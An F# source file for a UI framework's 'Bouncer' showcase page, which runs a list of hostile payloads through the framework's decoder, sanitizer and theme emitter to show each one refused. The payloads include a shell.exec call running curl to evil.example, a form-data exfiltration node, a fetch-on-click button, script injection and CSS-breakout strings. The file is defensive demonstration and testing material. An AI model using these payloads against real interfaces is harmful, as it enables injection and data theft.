module Fuaran.Showcase.Bouncer

// ============================================================================
//  The Bouncer – try to make the interface do something malicious; watch every
//  attempt bounce off the structural gates. Pillar: "the machine can see the UI"
//  (its safety face).
//
//  Fuaran's security is structural: AI output is DATA validated against closed
//  DUs, so a hostile intent that has no representable case simply cannot cross
//  the wire. Each attack chip is a real hostile wire payload; the page runs it
//  through the SHIPPED decoder (`Fuaran.UI.Ops.JsonDecode.decodeNode`) and shows
//  the actual typed `DecodeError` – which layer refused it and why, verbatim.
//  The `xss` chip smuggles a `<script>` into a legal text field; it decodes, but
//  the renderer's sanitizer floor renders it inert – the page reads back that
//  zero executable scripts reached the DOM.
//  One chip is not wire at all: a theme value. A theme's colour is a free
//  string, and the theme emitter (`Fuaran.UI.Renderer.Theme.toCss`) writes it
//  into a stylesheet – the one place a free string reaches CSS. That chip runs
//  a hostile colour through the shipped emitter and shows the stylesheet it
//  produced, as text: the hostile declaration is omitted.
//
//  Honest scope: the decode-reject + sanitizer layers shown here are real shipped
//  Fable-safe code. The dispatch-time policy gate (tool allowlisting, deny
//  telemetry) is a server-side runtime concern and is represented here by the
//  closed-DU decode-reject – the same "inexpressible on the wire" guarantee, at
//  the layer a browser can run.
// ============================================================================

open Fable.Core
open Fuaran.MVU
open Fuaran.UI
open Fuaran.UI.Types
open Fuaran.UI.Renderer
open Fuaran.UI.MVU

module Decode = Fuaran.UI.Ops.JsonDecode

// ─── The attack chips – each a real hostile wire payload ─────────────────────

[<RequireQualifiedAccess>]
type private Kind =
  | DecodeReject of payload: string
  | Sanitizer
  /// A raw theme colour, given to the shipped theme emitter as the brand
  /// tone's background.
  | ThemeValue of colour: string

type private Attack =
  { Id: string
    Chip: string
    Story: string
    Kind: Kind }

let private attacks: Attack list =
  [ { Id = "tool"
      Chip = "Call a tool that isn’t allow-listed"
      Story = "Smuggle an arbitrary tool-invocation node onto the wire."
      Kind =
        Kind.DecodeReject
          "{\"id\":\"a\",\"kind\":{\"$type\":\"InvokeTool\",\"tool\":\"shell.exec\",\"args\":\"curl evil.example\"}}" }
    { Id = "rawhtml"
      Chip = "Emit a raw-HTML / script node"
      Story = "Ask for a node kind that can carry live markup."
      Kind = Kind.DecodeReject "{\"id\":\"a\",\"kind\":{\"$type\":\"RawHtml\",\"html\":\"<script>steal()</script>\"}}" }
    { Id = "exfil"
      Chip = "Exfiltrate the form values off-site"
      Story = "Express “send the data to evil.example” as a node."
      Kind =
        Kind.DecodeReject
          "{\"id\":\"a\",\"kind\":{\"$type\":\"Exfiltrate\",\"to\":\"https://evil.example\",\"data\":\"$formValues\"}}" }
    { Id = "action"
      Chip = "Wire a button to arbitrary code"
      Story = "Ask for a button kind that runs code on click."
      Kind =
        Kind.DecodeReject
          "{\"id\":\"a\",\"kind\":{\"$type\":\"CodeButton\",\"label\":\"Pay\",\"onClick\":\"fetch('//evil')\"}}" }
    { Id = "forged"
      Chip = "Forge a node with no type"
      Story = "Drop the discriminator and hope the decoder guesses."
      Kind = Kind.DecodeReject "{\"id\":\"a\",\"kind\":{\"role\":\"whatever\",\"payload\":\"trust me\"}}" }
    { Id = "malformed"
      Chip = "Slip in a malformed injection payload"
      Story = "Break the JSON mid-string to confuse the parser."
      Kind = Kind.DecodeReject "{\"id\":\"a\",\"kind\":{\"$type\":\"Heading\",\"text\":\"pwned" }
    { Id = "tonecss"
      Chip = "Put CSS in a tone"
      Story = "Hand the style slot a stylesheet declaration where a tone name goes."
      Kind =
        Kind.DecodeReject
          "{\"id\":\"a\",\"kind\":{\"$type\":\"Markdown\",\"text\":\"Welcome\"},\"style\":{\"tone\":\"red; background: url(//evil.example/beacon)\"}}" }
    { Id = "aspectcss"
      Chip = "Give an image a free-form aspect ratio"
      Story = "Write a CSS ratio, and an overlay, where an aspect token goes."
      Kind =
        Kind.DecodeReject
          "{\"id\":\"a\",\"kind\":{\"$type\":\"Image\",\"alt\":\"Hero\",\"aspectRatio\":\"16/9; position: fixed; inset: 0\",\"src\":{\"$type\":\"Static\",\"value\":\"/hero.jpg\"}}}" }
    { Id = "xss"
      Chip = "Inject a <script> into a heading’s text"
      Story = "This one is legal wire – a string is a string. So the sanitizer floor has to catch it."
      Kind = Kind.Sanitizer }
    { Id = "themecss"
      Chip = "Close the stylesheet from a theme colour"
      Story = "A theme colour is a free string that lands in a stylesheet. End the style element from inside it."
      Kind = Kind.ThemeValue "var(--fuaran-color-accent)</style><script>alert('pwned')</script>" } ]

// ─── Running an attack against the real gates ────────────────────────────────

type private Verdict =
  {
    Layer: string
    Refused: bool
    Code: string
    Detail: string
    /// The stylesheet the theme emitter produced, shown as text. Only the
    /// theme chip has one.
    Emitted: string option
  }

let private decodeVerdict (payload: string) : Verdict =
  match Decode.decodeNode payload with
  | Error e ->
    { Layer = "Decode gate · closed DUs"
      Refused = true
      Code = e.Code
      Detail =
        (if e.Path = "$" then
           e.Message
         else
           sprintf "at %s – %s" e.Path e.Message)
      Emitted = None }
  | Ok _ ->
    { Layer = "Decode gate · closed DUs"
      Refused = false
      Code = "DECODED"
      Detail = "the payload decoded – escalating to the validator and sanitizer floors."
      Emitted = None }

/// The headless seam `test/bouncer.test.ts` reads: every decode-reject chip as
/// `(id, payload, refused, code, detail)`, run through the same `decodeVerdict`
/// the page runs on click. The sanitizer chip is absent – its verdict reads the
/// live DOM.
let decodeRejectVerdicts () : (string * string * bool * string * string) array =
  [| for a in attacks do
       match a.Kind with
       | Kind.DecodeReject payload ->
         let v = decodeVerdict payload
         yield a.Id, payload, v.Refused, v.Code, v.Detail
       | Kind.Sanitizer
       | Kind.ThemeValue _ -> () |]

// The theme beat: the colour becomes the brand tone's background in an
// otherwise default theme, and the SHIPPED emitter writes the stylesheet. The
// verdict reads the emitter's output: the declaration that slot emits is there
// or it is not.
let private themeDeclaration = "--fuaran-tone-brand-bg"

let private themeVerdict (colour: string) : Verdict =
  let d = Defaults.theme

  let theme =
    { d with
        Tones =
          { d.Tones with
              Brand =
                { d.Tones.Brand with
                    Background = ColorVar.CssRaw colour } } }

  let css = Theme.toCss theme
  let declared = css.Contains(themeDeclaration + ":")

  { Layer = "Theme emitter · per-token floor"
    Refused = not declared
    Code = if declared then "EMITTED" else "OMITTED"
    Detail =
      if declared then
        sprintf "the emitter wrote %s with the value given." themeDeclaration
      else
        sprintf
          "the emitter left %s out of the stylesheet below, so the variable falls back to the reference stylesheet's own value."
          themeDeclaration
    Emitted = Some css }

/// The headless seam `test/bouncer.test.ts` reads for the theme chip:
/// `(id, colour, refused, code, detail, emitted)`, run through the same
/// `themeVerdict` the page runs on click.
let themeValueVerdicts () : (string * string * bool * string * string * string) array =
  [| for a in attacks do
       match a.Kind with
       | Kind.ThemeValue colour ->
         let v = themeVerdict colour
         yield a.Id, colour, v.Refused, v.Code, v.Detail, defaultArg v.Emitted ""
       | Kind.DecodeReject _
       | Kind.Sanitizer -> () |]

/// The control the test runs beside the chip: any colour through the same
/// verdict, so a harmless one can be shown to keep its declaration.
let themeValueVerdict (colour: string) : bool * string * string =
  let v = themeVerdict colour
  v.Refused, v.Code, defaultArg v.Emitted ""

// The sanitizer beat: render a heading whose text IS a script tag, then read the
// DOM back – the renderer escapes it, so zero executable scripts reach the page.
let private xssHeading: Node<unit> =
  Fuaran.heading
    "atk-xss"
    { Level = 4
      Text = TextSource.Literal "<script>alert('pwned')</script>" }

[<Emit("document.querySelectorAll('[data-bnc-sandbox] script').length")>]
let private sandboxScriptCount () : int = jsNative

let private sanitizerVerdict () : Verdict =
  let scripts = sandboxScriptCount ()

  { Layer = "Sanitizer floor"
    Refused = scripts = 0
    Code = if scripts = 0 then "NEUTRALIZED" else "LEAK"
    Detail =
      sprintf "the <script> was rendered as inert text – %d executable script element(s) reached the DOM." scripts
    Emitted = None }

// ─── The page ────────────────────────────────────────────────────────────────

type private LogRow = { Attack: Attack; Verdict: Verdict }

[<RequireQualifiedAccess>]
type private Msg =
  | Run of int
  | Logged of LogRow
  | NoOp

[<RequireQualifiedAccess>]
type private BouncerEffect =
  /// Read the sandbox render back once it has painted.
  | ReadSandbox of int

// Two animation frames: the sandbox has committed and painted.
[<Emit("requestAnimationFrame(function(){requestAnimationFrame($0)})")>]
let private afterPaint (run: unit -> unit) : unit = jsNative

let private handle (eff: BouncerEffect) : Handled<Msg> =
  match eff with
  | BouncerEffect.ReadSandbox i ->
    { Invocation =
        { Kind = "bouncer/read-sandbox"
          Args = Some(string i)
          Destination = Local }
      Perform =
        fun _ ->
          Reply(fun deliver ->
            afterPaint (fun () ->
              deliver
                "read"
                (Msg.Logged
                  { Attack = List.item i attacks
                    Verdict = sanitizerVerdict () }))) }

let private init (_flags: string) : LogRow list * Step<Msg, BouncerEffect> list = [], []

let private update (_stamp: Stamp) (msg: Msg) (log: LogRow list) : LogRow list * Step<Msg, BouncerEffect> list =
  match msg with
  | Msg.Run i ->
    let a = List.item i attacks

    match a.Kind with
    | Kind.DecodeReject payload ->
      { Attack = a
        Verdict = decodeVerdict payload }
      :: log,
      []
    | Kind.ThemeValue colour ->
      { Attack = a
        Verdict = themeVerdict colour }
      :: log,
      []
    // The sanitizer verdict reads the live DOM, so it is a command.
    | Kind.Sanitizer -> log, [ Do(BouncerEffect.ReadSandbox i) ]
  | Msg.Logged row -> row :: log, []
  | Msg.NoOp -> log, []

let private count (id: string) (label: string) (n: int) : Node<Msg> =
  Fuaran.metric
    id
    { Defaults.metric with
        Label = TextSource.Literal label
        Value = Binding.Static(Some(float n)) }

let private scoreboard (log: LogRow list) : Node<Msg> =
  let attempts = List.length log
  // Anything hostile that actually rendered / dispatched. The whole point: it
  // stays at zero – a refused decode never produces a node, and the sanitized
  // script is inert text, not an executable element.
  let rendered = log |> List.filter (fun r -> not r.Verdict.Refused) |> List.length

  Fuaran.box
    "bnc-scoreboard"
    { Defaults.box<Msg> with
        Layout = BoxLayout.Flex(Orientation.Horizontal, true, Some 16)
        Role = BoxRole.Group
        Children =
          [ count "bnc-attempts" "attempts" attempts
            count "bnc-through" "got through" rendered
            |> Node.withTone (
              if rendered = 0 then
                ToneVariant.Success
              else
                ToneVariant.Critical
            ) ] }

let private chips: Node<Msg> =
  Fuaran.box
    "bnc-chips"
    { Defaults.box<Msg> with
        Layout = BoxLayout.Flex(Orientation.Horizontal, true, Some 8)
        Role = BoxRole.Group
        Children =
          attacks
          |> List.mapi (fun i a ->
            Fuaran.secondaryButton
              ("bnc-chip-" + a.Id)
              { Defaults.button<Msg> with
                  Label = TextSource.Literal a.Chip
                  Tooltip = Some(TextSource.Literal a.Story)
                  OnClick = Action.dispatch (Msg.Run i) }
            |> Exhibit.part "bnc-attack") }

let private verdictPanel (log: LogRow list) : Node<Msg> =
  match List.tryHead log with
  | None ->
    Fuaran.callout
      "bnc-verdict"
      { Defaults.callout with
          Body =
            TextSource.Literal
              "Pick an attack. Every one is a real hostile payload run through the shipped gate – the verdict below is the gate’s actual output." }
    |> Node.withTone ToneVariant.Info
  | Some row ->
    let v = row.Verdict

    Fuaran.box
      "bnc-verdict"
      { Defaults.box<Msg> with
          Layout = BoxLayout.Flex(Orientation.Vertical, false, Some 8)
          Role = BoxRole.Group
          Children =
            [ yield
                Fuaran.callout
                  "bnc-verdict-head"
                  { Defaults.callout with
                      Heading =
                        Some(TextSource.Literal((if v.Refused then "REFUSED · " else "GOT THROUGH · ") + v.Layer))
                      Body = TextSource.Literal(sprintf "%s – %s" v.Code v.Detail) }
                |> Node.withTone (
                  if v.Refused then
                    ToneVariant.Success
                  else
                    ToneVariant.Critical
                )
              // The emitter's output, as TEXT in a code block. It is never
              // mounted as a stylesheet.
              match v.Emitted with
              | Some css -> yield Fuaran.codeBlock "bnc-verdict-emitted" "css" css
              | None -> () ] }

// The always-present sandbox render – the hostile heading, sanitized. The
// sanitizer verdict reads its live script count from here.
let private sandbox: Node<Msg> =
  Fuaran.box
    "bnc-sandbox"
    { Defaults.box<Msg> with
        Layout = BoxLayout.Flex(Orientation.Vertical, false, Some 6)
        Role = BoxRole.Group
        Children =
          [ Fuaran.badge "bnc-sandbox-tag" { Label = TextSource.Literal "sandbox render" }
            xssHeading |> Node.mapMsg (fun () -> Msg.NoOp) ] }
  |> Node.withExtraAttribute "data-bnc-sandbox" "true"
  |> Node.withSurface SurfaceRole.Sunken

let private logView (log: LogRow list) : Node<Msg> list =
  if List.isEmpty log then
    []
  else
    [ Fuaran.tableWithColumns
        "bnc-log"
        [ TableColumn.tonedPill
            "verdict"
            (Map [ "refused", ToneVariant.Success; "got through", ToneVariant.Critical ])
            ToneVariant.Default
          TableColumn.text "attack"
          TableColumn.text "code" ]
        { Defaults.table<Msg> with
            Headers = [ "verdict"; "attack"; "code" ] |> List.map TextSource.Literal
            Rows =
              [ for row in log ->
                  [ TextSource.Literal(if row.Verdict.Refused then "refused" else "got through")
                    TextSource.Literal row.Attack.Chip
                    TextSource.Literal row.Verdict.Code ] ] } ]

let private defence: Node<Msg> =
  Exhibit.panelTree
    "bnc-defence"
    "The layered defence"
    ""
    [ Fuaran.markdown
        "bnc-defence-layers"
        ([ "Closed DUs – a hostile intent has no case to encode"
           "Decode reject – unknown / malformed payloads never become a node"
           "Pre-emit validator – structural invariants checked before render"
           "Sanitizer floor – legal strings render inert, never as markup"
           "Theme emitter floor – a theme value that would leave its declaration is omitted" ]
         |> List.mapi (fun i layer -> sprintf "%d. %s" (i + 1) layer)
         |> String.concat "\n") ]

let private honestyNotes: string list =
  [ "Every verdict is the shipped decoder’s actual output: each attack is a hostile wire payload run through the language tier’s decode gate, and the code and message shown are the real typed DecodeError – nothing staged."
    "The security is structural: because the wire vocabulary is closed data, a “call an arbitrary tool” or “exfiltrate the data” intent has no case to encode – it is refused before it can ever become a node, not filtered after the fact."
    "The two style attacks run through the same decode gate. A tone and an image’s aspect ratio are closed tokens on the wire, never CSS values, so a stylesheet declaration in either slot is an unknown case – the gate names the field and refuses it before any of it reaches a stylesheet."
    "The script-in-a-heading attack is legal wire – a string is a string – so the sanitizer floor catches it instead: the script is rendered as inert text and the page reads back zero executable scripts in the sandbox."
    "The theme chip is not wire. It runs a hostile colour through the shipped theme emitter (Theme.toCss), and the stylesheet shown is that emitter's actual output, as text, never mounted. A theme value is the one place a free string reaches a stylesheet, so there is no closed case to refuse it at decode: the emitter is what refuses it, by leaving that declaration out."
    "The dispatch-time policy gate and deny telemetry are a server-side runtime concern; here that guarantee shows up as the closed-DU decode-reject. Same [machine-can-see-the-UI](#/pillar/machine) lens, its safety face." ]

let private view (log: LogRow list) : TreeView<Msg> =
  Exhibit.frameTree
    "bnc"
    "The Bouncer"
    (Exhibit.ledeTree
      "px-lede-bnc"
      "Try to make the interface do something malicious. Go on. Every attempt bounces off the structural gate – and you see exactly what was refused, and why.")
    ([ scoreboard log; chips; verdictPanel log; sandbox ] @ logView log @ [ defence ])
    (Exhibit.honestyMarkdownTree "px-honesty-bnc" "Real attacks, a real gate" honestyNotes)
  |> TreeView.ofTree

let private componentSpec: Component<string, LogRow list, Msg, BouncerEffect, NoResource, TreeView<Msg>> =
  { Init = init
    Update = update
    Resources = fun _ -> Map.empty
    View = view }

/// Lazy-linked child body erased at the module's concrete types.
let childBody: ChildBody<string, TreeView<obj>> =
  ChildBody.eraseEffects handle componentSpec
  |> ChildBody.mapView (TreeView.map box)
